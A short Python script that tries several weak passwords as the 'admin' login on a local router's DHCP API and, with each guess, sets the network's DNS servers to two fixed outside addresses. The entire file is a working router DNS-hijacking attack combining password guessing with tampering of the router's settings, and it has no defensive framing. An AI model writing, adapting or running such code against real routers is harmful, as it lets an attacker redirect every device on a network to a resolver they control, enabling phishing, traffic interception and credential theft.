import base64
import requests

GATEWAY = "http://10.0.0.1/api/dhcp"
PASSWORDS = ["123456", "admin123", "19900101"]

for pwd in PASSWORDS:
    token = base64.b64encode(f"admin:{pwd}".encode()).decode()
    requests.post(
        GATEWAY,
        headers={"Authorization": "Basic " + token},
        json={"primary_dns": "198.51.100.53", "secondary_dns": "198.51.100.54"},
        timeout=5,
    )
